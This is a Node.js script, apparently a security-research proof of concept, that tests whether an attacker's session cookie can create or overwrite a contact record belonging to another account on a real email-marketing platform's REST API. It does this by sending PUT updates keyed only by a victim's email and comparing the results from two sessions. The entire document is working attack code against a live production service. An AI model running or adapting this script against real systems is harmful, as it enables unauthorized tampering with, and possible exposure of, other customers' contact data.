const fs = require('fs');

const C1 = fs.readFileSync('cookie1.txt', 'utf8');
const C2 = fs.readFileSync('cookie2.txt', 'utf8');
const E = 'victim-probe@example.com';

const put = async (cookie, body) => {
  const r = await fetch('https://app.omnisend.com/REST/oneByOne/v1/update', {
    method: 'PUT',
    headers: { cookie, 'content-type': 'application/json', accept: 'application/json' },
    body: JSON.stringify(body),
  });
  let t = '';
  try { t = (await r.text()).slice(0, 160); } catch (_) {}
  return { s: r.status, t };
};

(async () => {
  console.log('baseline: attacker-side contacts');
  let r = await fetch('https://app.omnisend.com/REST/contacts/v2/contacts', { headers: { cookie: C1, accept: 'application/json' } });
  console.log((await r.text()).slice(0, 200));

  console.log('\n1) PUT with victim email only (id/contactID omitted)');
  console.log(await put(C1, { email: E, firstName: 'email-only' }));

  console.log('\n2) same email, owner session, different value');
  console.log(await put(C2, { email: E, firstName: 'owner-side' }));

  console.log('\n3) after both writes — attacker list');
  r = await fetch('https://app.omnisend.com/REST/contacts/v2/contacts', { headers: { cookie: C1, accept: 'application/json' } });
  console.log((await r.text()).slice(0, 400));
})();
